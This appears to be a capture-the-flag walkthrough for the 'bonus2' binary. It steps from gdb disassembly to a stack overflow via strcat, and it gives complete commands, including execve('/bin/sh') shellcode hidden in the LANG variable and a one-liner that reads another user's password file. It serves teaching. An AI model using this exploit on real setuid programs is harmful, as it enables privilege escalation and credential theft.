# Bonus 2


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
export LANG="$(echo -ne 'fiAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80')"
echo cat /home/user/bonus3/.pass | ./bonus2 AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA $(echo -ne 'BBBBBBBBBBBBBBBBBB\x1f\xff\xff\xbf')
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 bonus2 bonus2   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 bonus2 bonus2  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 bonus2 bonus2 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 bonus3 users  5664 Mar  6  2016 bonus2
> -rw-r--r--+ 1 bonus2 bonus2   65 Sep 23  2015 .pass
> -rw-r--r--  1 bonus2 bonus2  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `bonus2` binary:
```bash
gdb -q ./bonus2
info function
```

> ```asm
> 0x08048318  _init
> 0x08048360  memcmp
> 0x08048360  memcmp@plt
> 0x08048370  strcat
> 0x08048370  strcat@plt
> 0x08048380  getenv
> 0x08048380  getenv@plt
> 0x08048390  puts
> 0x08048390  puts@plt
> 0x080483a0  __gmon_start__
> 0x080483a0  __gmon_start__@plt
> 0x080483b0  __libc_start_main
> 0x080483b0  __libc_start_main@plt
> 0x080483c0  strncpy
> 0x080483c0  strncpy@plt
> 0x080483d0  _start
> 0x08048400  __do_global_dtors_aux
> 0x08048460  frame_dummy
> 0x08048484  greetuser
> 0x08048529  main
> 0x08048640  __libc_csu_init
> 0x080486b0  __libc_csu_fini
> 0x080486b2  __i686.get_pc_thunk.bx
> 0x080486c0  __do_global_ctors_aux
> 0x080486ec  _fini
> ```
> The interesting functions are `greetuser` and `main`. Let's disassemble them.


#### Step 3:


- Let's disassemble those functions:

```bash
set pagination off
disas greetuser
disas main
```

> ```asm
> Dump of assembler code for function greetuser:
>     0x08048484 <+0>:     push   %ebp
>     0x08048485 <+1>:     mov    %esp,%ebp
>     0x08048487 <+3>:     sub    $0x58,%esp                ; allocate 88 bytes on stack (greeting buf at ebp - 0x48)
>     0x0804848a <+6>:     mov    0x8049988,%eax            ; %eax = language (0x8049988)
>     0x0804848f <+11>:    cmp    $0x1,%eax                 ; language == 1 ?
>     0x08048492 <+14>:    je     0x80484ba <greetuser+54>  ; if language == 1 -> Finnish greeting
>     0x08048494 <+16>:    cmp    $0x2,%eax                 ; language == 2 ?
>     0x08048497 <+19>:    je     0x80484e9 <greetuser+101> ; if language == 2 -> Dutch greeting
>     0x08048499 <+21>:    test   %eax,%eax                 ; language == 0 ?
>     0x0804849b <+23>:    jne    0x804850a <greetuser+134> ; if language != 0, 1, 2 -> leave greeting uninitialized
>     0x0804849d <+25>:    mov    $0x8048710,%edx           ; %edx = "Hello " (0x8048710, 6 bytes + NUL)
>     0x080484a2 <+30>:    lea    -0x48(%ebp),%eax          ; %eax = &greeting[0] (ebp - 0x48)
>     0x080484a5 <+33>:    mov    (%edx),%ecx               ; copy 4 bytes ("Hell")
>     0x080484a7 <+35>:    mov    %ecx,(%eax)
>     0x080484a9 <+37>:    movzwl 0x4(%edx),%ecx            ; copy 2 bytes ("o ")
>     0x080484ad <+41>:    mov    %cx,0x4(%eax)
>     0x080484b1 <+45>:    movzbl 0x6(%edx),%edx            ; copy 1 byte ('\0')
>     0x080484b5 <+49>:    mov    %dl,0x6(%eax)
>     0x080484b8 <+52>:    jmp    0x804850a <greetuser+134>
>     0x080484ba <+54>:    mov    $0x8048717,%edx           ; %edx = "Hyvää päivää " (0x8048717)
>     0x080484bf <+59>:    lea    -0x48(%ebp),%eax          ; %eax = &greeting[0]
>     0x080484c2 <+62>:    mov    (%edx),%ecx               ; copy 16 bytes + 2 bytes + 1 byte into greeting
>     0x080484c4 <+64>:    mov    %ecx,(%eax)
>     0x080484c6 <+66>:    mov    0x4(%edx),%ecx
>     0x080484c9 <+69>:    mov    %ecx,0x4(%eax)
>     0x080484cc <+72>:    mov    0x8(%edx),%ecx
>     0x080484cf <+75>:    mov    %ecx,0x8(%eax)
>     0x080484d2 <+78>:    mov    0xc(%edx),%ecx
>     0x080484d5 <+81>:    mov    %ecx,0xc(%eax)
>     0x080484d8 <+84>:    movzwl 0x10(%edx),%ecx
>     0x080484dc <+88>:    mov    %cx,0x10(%eax)
>     0x080484e0 <+92>:    movzbl 0x12(%edx),%edx
>     0x080484e4 <+96>:    mov    %dl,0x12(%eax)
>     0x080484e7 <+99>:    jmp    0x804850a <greetuser+134>
>     0x080484e9 <+101>:   mov    $0x804872a,%edx           ; %edx = "Goedemiddag! " (0x804872a)
>     0x080484ee <+106>:   lea    -0x48(%ebp),%eax          ; %eax = &greeting[0]
>     0x080484f1 <+109>:   mov    (%edx),%ecx               ; copy 12 bytes + 2 bytes into greeting
>     0x080484f3 <+111>:   mov    %ecx,(%eax)
>     0x080484f5 <+113>:   mov    0x4(%edx),%ecx
>     0x080484f8 <+116>:   mov    %ecx,0x4(%eax)
>     0x080484fb <+119>:   mov    0x8(%edx),%ecx
>     0x080484fe <+122>:   mov    %ecx,0x8(%eax)
>     0x08048501 <+125>:   movzwl 0xc(%edx),%edx
>     0x08048505 <+129>:   mov    %dx,0xc(%eax)
>     0x08048509 <+133>:   nop
>     0x0804850a <+134>:   lea    0x8(%ebp),%eax            ; %eax = &arg1 (by-value struct/array copy of 0x4c bytes on stack)
>     0x0804850d <+137>:   mov    %eax,0x4(%esp)            ; arg2 = &arg1 (src for strcat)
>     0x08048511 <+141>:   lea    -0x48(%ebp),%eax          ; %eax = &greeting[0]
>     0x08048514 <+144>:   mov    %eax,(%esp)               ; arg1 = greeting (dest for strcat)
>     0x08048517 <+147>:   call   0x8048370 <strcat@plt>    ; strcat(greeting, passed_data)
>     0x0804851c <+152>:   lea    -0x48(%ebp),%eax          ; %eax = &greeting[0]
>     0x0804851f <+155>:   mov    %eax,(%esp)               ; arg1 = greeting
>     0x08048522 <+158>:   call   0x8048390 <puts@plt>      ; puts(greeting)
>     0x08048527 <+163>:   leave  
>     0x08048528 <+164>:   ret    
> End of assembler dump.
> ```

> ```asm
> Dump of assembler code for function main:
>     0x08048529 <+0>:     push   %ebp
>     0x0804852a <+1>:     mov    %esp,%ebp
>     0x0804852c <+3>:     push   %edi
>     0x0804852d <+4>:     push   %esi
>     0x0804852e <+5>:     push   %ebx
>     0x0804852f <+6>:     and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x08048532 <+9>:     sub    $0xa0,%esp                ; allocate 160 bytes on stack
>     0x08048538 <+15>:    cmpl   $0x3,0x8(%ebp)            ; argc == 3 ?
>     0x0804853c <+19>:    je     0x8048548 <main+31>       ; if argc == 3, continue
>     0x0804853e <+21>:    mov    $0x1,%eax                 ; return value = 1
>     0x08048543 <+26>:    jmp    0x8048630 <main+263>      ; return 1
>     0x08048548 <+31>:    lea    0x50(%esp),%ebx           ; %ebx = &data[0] (at esp + 0x50, 0x4c = 76 bytes)
>     0x0804854c <+35>:    mov    $0x0,%eax                 ; fill value = 0
>     0x08048551 <+40>:    mov    $0x13,%edx                ; count = 0x13 (19 dwords = 76 bytes)
>     0x08048556 <+45>:    mov    %ebx,%edi
>     0x08048558 <+47>:    mov    %edx,%ecx
>     0x0804855a <+49>:    rep stos %eax,%es:(%edi)         ; zero 76 bytes at [esp+0x50 .. esp+0x9b]
>     0x0804855c <+51>:    mov    0xc(%ebp),%eax            ; %eax = argv
>     0x0804855f <+54>:    add    $0x4,%eax                 ; %eax = &argv[1]
>     0x08048562 <+57>:    mov    (%eax),%eax               ; %eax = argv[1]
>     0x08048564 <+59>:    movl   $0x28,0x8(%esp)           ; arg3 = 0x28 (40 bytes)
>     0x0804856c <+67>:    mov    %eax,0x4(%esp)            ; arg2 = argv[1]
>     0x08048570 <+71>:    lea    0x50(%esp),%eax           ; %eax = &data[0]
>     0x08048574 <+75>:    mov    %eax,(%esp)               ; arg1 = data + 0
>     0x08048577 <+78>:    call   0x80483c0 <strncpy@plt>   ; strncpy(data, argv[1], 0x28)
>     0x0804857c <+83>:    mov    0xc(%ebp),%eax            ; %eax = argv
>     0x0804857f <+86>:    add    $0x8,%eax                 ; %eax = &argv[2]
>     0x08048582 <+89>:    mov    (%eax),%eax               ; %eax = argv[2]
>     0x08048584 <+91>:    movl   $0x20,0x8(%esp)           ; arg3 = 0x20 (32 bytes)
>     0x0804858c <+99>:    mov    %eax,0x4(%esp)            ; arg2 = argv[2]
>     0x08048590 <+103>:   lea    0x50(%esp),%eax           ; %eax = &data[0]
>     0x08048594 <+107>:   add    $0x28,%eax                ; %eax = data + 0x28 (+40 bytes)
>     0x08048597 <+110>:   mov    %eax,(%esp)               ; arg1 = data + 0x28
>     0x0804859a <+113>:   call   0x80483c0 <strncpy@plt>   ; strncpy(data + 0x28, argv[2], 0x20)
>     0x0804859f <+118>:   movl   $0x8048738,(%esp)         ; arg1 = "LANG" (0x8048738)
>     0x080485a6 <+125>:   call   0x8048380 <getenv@plt>    ; %eax = getenv("LANG")
>     0x080485ab <+130>:   mov    %eax,0x9c(%esp)           ; [esp+0x9c] = lang_env
>     0x080485b2 <+137>:   cmpl   $0x0,0x9c(%esp)           ; lang_env == NULL ?
>     0x080485ba <+145>:   je     0x8048618 <main+239>      ; if NULL, skip language checks
>     0x080485bc <+147>:   movl   $0x2,0x8(%esp)            ; arg3 = 2
>     0x080485c4 <+155>:   movl   $0x804873d,0x4(%esp)      ; arg2 = "fi" (0x804873d)
>     0x080485cc <+163>:   mov    0x9c(%esp),%eax           ; %eax = lang_env
>     0x080485d3 <+170>:   mov    %eax,(%esp)               ; arg1 = lang_env
>     0x080485d6 <+173>:   call   0x8048360 <memcmp@plt>    ; memcmp(lang_env, "fi", 2)
>     0x080485db <+178>:   test   %eax,%eax                 ; equal ?
>     0x080485dd <+180>:   jne    0x80485eb <main+194>      ; if != 0, check "nl"
>     0x080485df <+182>:   movl   $0x1,0x8049988            ; language = 1
>     0x080485e9 <+192>:   jmp    0x8048618 <main+239>
>     0x080485eb <+194>:   movl   $0x2,0x8(%esp)            ; arg3 = 2
>     0x080485f3 <+202>:   movl   $0x8048740,0x4(%esp)      ; arg2 = "nl" (0x8048740)
>     0x080485fb <+210>:   mov    0x9c(%esp),%eax           ; %eax = lang_env
>     0x08048602 <+217>:   mov    %eax,(%esp)               ; arg1 = lang_env
>     0x08048605 <+220>:   call   0x8048360 <memcmp@plt>    ; memcmp(lang_env, "nl", 2)
>     0x0804860a <+225>:   test   %eax,%eax                 ; equal ?
>     0x0804860c <+227>:   jne    0x8048618 <main+239>      ; if != 0, leave language = 0
>     0x0804860e <+229>:   movl   $0x2,0x8049988            ; language = 2
>     0x08048618 <+239>:   mov    %esp,%edx                 ; %edx = &arg1_copy on stack
>     0x0804861a <+241>:   lea    0x50(%esp),%ebx           ; %ebx = &data[0]
>     0x0804861e <+245>:   mov    $0x13,%eax                ; count = 0x13 (19 dwords = 76 bytes)
>     0x08048623 <+250>:   mov    %edx,%edi
>     0x08048625 <+252>:   mov    %ebx,%esi
>     0x08048627 <+254>:   mov    %eax,%ecx
>     0x08048629 <+256>:   rep movsl %ds:(%esi),%es:(%edi)  ; copy 76 bytes of data onto stack for greetuser
>     0x0804862b <+258>:   call   0x8048484 <greetuser>     ; greetuser(data)
>     0x08048630 <+263>:   lea    -0xc(%ebp),%esp
>     0x08048633 <+266>:   pop    %ebx
>     0x08048634 <+267>:   pop    %esi
>     0x08048635 <+268>:   pop    %edi
>     0x08048636 <+269>:   pop    %ebp
>     0x08048637 <+270>:   ret    
> End of assembler dump.
> ```
> 1. Takes "LANG" from env ==> It must be either "fi" or "nl" to set the language to Finnish or Dutch, respectively. Otherwise, it defaults to English.
> 2. Copies argv[1] into data.first (40 bytes) and argv[2] into data.second (32 bytes) using `strncpy`.<br>
>    ==> We'll have to not null-terminate it to overflow into data.second.


#### Step 4:

Let's see if we can overwrite the EIP!

- First argument: 40 bytes of junk
```bash
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

- Second argument: Our pattern to overwrite the EIP
```bash
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag
```

- All together:
```bash
export LANG=fi
gdb -q ./bonus2
run AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag
```

> ```
> Hyvää päivää AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab
> 
> Program received signal SIGSEGV, Segmentation fault.
> 0x41366141 in ?? ()
> ```
> It gives an offset of `18`.

Now, we just need a space where we can put our shellcode.<br>
And good news, we have the "LANG" environment variable!


#### Step 5:

- Let's fill the LANG environment variable with our shellcode:
```bash
export LANG="$(echo -ne 'fiAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80')"
```

- Then let's see where it is in memory:
```bash
gdb -q ./bonus2
b *main+130
run whatever whatever
x/s $eax
```
> ```
> 0xbffffeb9:	  "fi", 'A' <repeats 100 times>, "1\311\367\341Qh//shh/bin\211\343\260\v\315\200"
> ```

- Our shellcode is at address: 0xbffffeb9 + 2 (`fi`) + 100 (`A`s) = 0xbfffff1f

- Now we can use that address to overwrite the EIP with our shellcode.
```bash
./bonus2 AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA $(echo -ne 'BBBBBBBBBBBBBBBBBB\x1f\xff\xff\xbf')
```


#### Step 6:

- Get the flag:
```bash
cat /home/user/bonus3/.pass
```


<br>

[[<<]](/bonus1/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/bonus3/walkthrough.md)
